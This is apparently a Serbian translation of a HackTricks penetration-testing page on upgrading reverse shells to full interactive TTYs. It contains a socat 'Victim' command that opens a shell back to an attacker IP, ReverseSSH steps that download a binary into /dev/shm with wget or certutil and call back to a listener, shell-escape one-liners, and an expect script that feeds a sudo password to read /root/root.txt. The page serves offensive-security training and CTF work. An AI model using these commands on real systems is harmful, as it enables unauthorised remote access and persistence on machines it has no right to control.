# <span class="translation-source-anchor" id="full-ttys"></span>Potpuni TTY-ji

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="full-tty"></span>Potpuni TTY

`/etc/shells` sadrži putanje do važećih ljuski za prijavu i koriste ga neki programi; to nije univerzalan preduslov za dodelu PTY-ja.<sup>[[3]](#references)[[4]](#references)</sup> Ako program kao što je `pkexec` odbije `SHELL` uz poruku `The value for the SHELL variable was not found in the /etc/shells file`, proverite da li se tačna putanja do ljuske (na primer, `/bin/bash`) nalazi u datoteci `/etc/shells`.<sup>[[10]](#references)</sup> Niz komandi za oporavak `CTRL+Z`/`fg` u nastavku koristi Bash-ovu kontrolu poslova; ako trenutna ljuska nije Bash, pokrenite Bash pre nego što upotrebite taj niz komandi.<sup>[[7]](#references)</sup>

#### Python

Python-ov `pty.spawn` pokreće program povezan sa standardnim ulaznim, izlaznim i izlaznim tokovima za greške trenutnog procesa, čime Bash dobija pseudoterminal u ovoj sesiji.<sup>[[4]](#references)</sup>

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

> [!TIP]
> Možete dobiti **broj** **redova** i **kolona** pokretanjem **`stty -a`**; opcija `-a` prikazuje sva trenutna podešavanja terminala. Izlaz ove komande zavisi od terminala, zato koristite vrednosti koje prijavljuje trenutna sesija.<sup>[[11]](#references)</sup>

#### <span class="translation-source-anchor" id="script"></span>скрипта

Alat `script` snima sesiju terminala; ovde `/dev/null` odbacuje transkript, `-q` potiskuje poruke o početku i završetku, a `-c` pokreće Bash umesto podrazumevane ljuske.<sup>[[5]](#references)</sup>

```bash
script /dev/null -qc /bin/bash #/dev/null is to not store anything
```

Nakon bilo kog od ova dva načina pokretanja PTY-ja, suspendujte Netcat sesiju i vratite je uz lokalni sirovi režim, a zatim podesite okruženje i dimenzije udaljenog terminala:

```bash
(inside the nc session) CTRL+Z;stty raw -echo; fg; ls; export SHELL=/bin/bash; export TERM=screen; stty rows 38 columns 116; reset;
```

#### socat

Slušač koristi trenutni terminal u sirovom režimu, uz isključeno lokalno ponavljanje unosa, i prihvata TCP veze na portu 4444. Komanda na žrtvi dodeljuje pty, spaja stderr, kreira sesiju, prosleđuje SIGINT i primenjuje razumne postavke terminala; dodajte `ctty` ako je detetu potreban kontrolni terminal.<sup>[[6]](#references)</sup>

```bash
#Listener:
socat file:`tty`,raw,echo=0 tcp-listen:4444

#Victim:
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:10.0.3.4:4444
```

### <span class="translation-source-anchor" id="spawn-shells"></span>**Pokretanje ljuski**

- `python -c 'import pty; pty.spawn("/bin/sh")'`
- `echo os.system('/bin/bash')`
- `/bin/sh -i`
- `script -qc /bin/bash /dev/null`
- `perl -e 'exec "/bin/sh";'`
- perl: `exec "/bin/sh";`
- ruby: `exec "/bin/sh"`
- lua: `os.execute('/bin/sh')`
- IRB: `exec "/bin/sh"`
- vi: `:!bash`
- vi: `:set shell=/bin/bash:shell`
- nmap (starije verzije sa opcijom `--interactive`): `!sh`

Nmap-ov izlaz je specifičan za verziju: Nmap je u novijim izdanjima uklonio režim `--interactive`, tako da `!sh` funkcioniše samo u starijim verzijama.<sup>[[13]](#references)</sup>

## ReverseSSH

Praktičan način za **interaktivni pristup ljusci**, kao i za **prenos datoteka** i **prosleđivanje portova**, jeste da na cilj postavite statički povezani SSH server [ReverseSSH](https://github.com/Fahrj/reverse-ssh).<sup>[[1]](#references)</sup>

U nastavku je primer za `x86` sa UPX-kompresovanom binarnom datotekom koju je projekat objavio. Za druge arhitekture ili izdanja, koristite [stranicu sa izdanjima](https://github.com/Fahrj/reverse-ssh/releases/latest/) za navigaciju.<sup>[[1]](#references)</sup>

1. Pripremite lokalni računar da prihvati dolaznu SSH vezu. U režimu osluškivanja, `-l` uključuje osluškivač, a `-p 4444` određuje port na kom prihvata vezu sa cilja.<sup>[[1]](#references)</sup>

```bash
# Drop it via your preferred way, e.g.
wget -q https://github.com/Fahrj/reverse-ssh/releases/latest/download/upx_reverse-sshx86 -O /dev/shm/reverse-ssh && chmod +x /dev/shm/reverse-ssh

/dev/shm/reverse-ssh -v -l -p 4444
```

- (2a) Linux cilj. Prenesite isti artefakt `upx_reverse-sshx86` u `/dev/shm/reverse-ssh` i učinite ga izvršnim. Parametar `-p 4444` na cilju određuje port osluškivača iznad, a `kali@10.0.0.2` navodi nalog i host na koji se uspostavlja povratna veza.<sup>[[1]](#references)</sup>

```bash
/dev/shm/reverse-ssh -p 4444 kali@10.0.0.2
```

- (2b) Windows cilj. Za potpuno interaktivni PowerShell potreban je Windows 10 build 17763; pogledajte [README projekta](https://github.com/Fahrj/reverse-ssh#features).<sup>[[1]](#references)</sup>

```bash
# Drop it via your preferred way, e.g.
certutil.exe -f -urlcache https://github.com/Fahrj/reverse-ssh/releases/latest/download/upx_reverse-sshx86.exe reverse-ssh.exe

reverse-ssh.exe -p 4444 kali@10.0.0.2
```

Primer za Windows koristi `certutil` sa opcijama `-f -urlcache`; Microsoft navodi da `-f` primorava preuzimanje sa URL-a i napominje da se dostupni parametri razlikuju u zavisnosti od verzije, zato proverite `certutil -?` ako ovaj oblik nije dostupan.<sup>[[12]](#references)</sup>

- Nakon uspešnog uspostavljanja povratne veze, osluškivač ReverseSSH-a u režimu povratne veze podrazumevano se vezuje za port `8888` (ili vrednost navedenu uz `-b`), a dolazne veze prihvataju bilo koje korisničko ime uz podrazumevanu lozinku `letmeinbrudipls`. Udaljena ljuska radi sa privilegijama naloga koji je pokrenuo `reverse-ssh(.exe)`.<sup>[[1]](#references)</sup>

```bash
# Interactive shell access
ssh -p 8888 127.0.0.1

# Bidirectional file transfer
sftp -P 8888 127.0.0.1
```

## Penelope

[Penelope](https://github.com/brightio/penelope) automatski nadograđuje Unix-ljuske sa povratnom vezom na PTY, menja veličinu Unix terminala i beleži interakcije sa ljuskom; za Windows ljuske pruža readline, ali ne i promenu veličine terminala u realnom vremenu.<sup>[[2]](#references)</sup>

![Interfejs Penelope rukovaoca ljuskama sa povratnom vezom](https://github.com/user-attachments/assets/27ab4b3a-780c-4c07-a855-fd80a194c01e)

Pokrenite `penelope` da bi podrazumevano osluškivao na `0.0.0.0:4444`; dolazne Unix-ljuske zatim se mogu automatski nadograditi i zabeležiti.<sup>[[2]](#references)</sup>

![Penelope rukuje dolaznom ljuskom i nadograđuje je](https://github.com/user-attachments/assets/27ab4b3a-780c-4c07-a855-fd80a194c01e)

## <span class="translation-source-anchor" id="no-tty"></span>Bez TTY-ja

Ako iz nekog razloga ne možete da dobijete potpuni TTY, **i dalje možete da komunicirate sa programima** koji očekuju unos korisnika. U sledećem primeru, Expect pokreće `sudo`, čeka njegov zahtev za lozinku, šalje lozinku i vraća kontrolu pomoću `interact`; `sudo -S` čita lozinku sa standardnog ulaza. Koristite ovo samo u ovlašćenom laboratorijskom okruženju i izbegavajte da stvarne akreditive čuvate u istoriji ljuske ili izvornim datotekama.<sup>[[8]](#references)[[9]](#references)</sup>

```bash
expect -c 'spawn sudo -S cat "/root/root.txt";expect "*password*";send "<THE_PASSWORD_OF_THE_USER>";send "\r\n";interact'
```

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [ReverseSSH — statički povezani SSH server sa funkcionalnošću povratne ljuske za CTF-ove i slično](https://github.com/Fahrj/reverse-ssh)
- [2] [Penelope — rukovalac ljuskama koji automatizuje nekoliko stvari kako bi olakšao rad](https://github.com/brightio/penelope)
- [3] [shells(5) — stranica Linux priručnika](https://man7.org/linux/man-pages/man5/shells.5.html)
- [4] [Python `pty` — Python dokumentacija](https://docs.python.org/3/library/pty.html)
- [5] [script(1) — stranica Linux priručnika](https://man7.org/linux/man-pages/man1/script.1.html)
- [6] [socat(1) — страница приручника за Linux](https://man7.org/linux/man-pages/man1/socat.1.html)
- [7] [Референтни приручник за Bash — управљање пословима](https://www.gnu.org/s/bash/manual/bash.html)
- [8] [sudo(8) — страница приручника за Linux](https://man7.org/linux/man-pages/man8/sudo.8.html)
- [9] [expect(1) — страница приручника за Linux](https://man7.org/linux/man-pages/man1/expect.1.html)
- [10] [pkexec.c](https://github.com/polkit-org/polkit/blob/main/src/programs/pkexec.c)
- [11] [stty(1) — страница приручника за Linux](https://man7.org/linux/man-pages/man1/stty.1.html)
- [12] [certutil](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)
- [13] [Дневник промена Nmap-а](https://nmap.org/changelog.html)

{{#include ../../banners/hacktricks-training.md}}
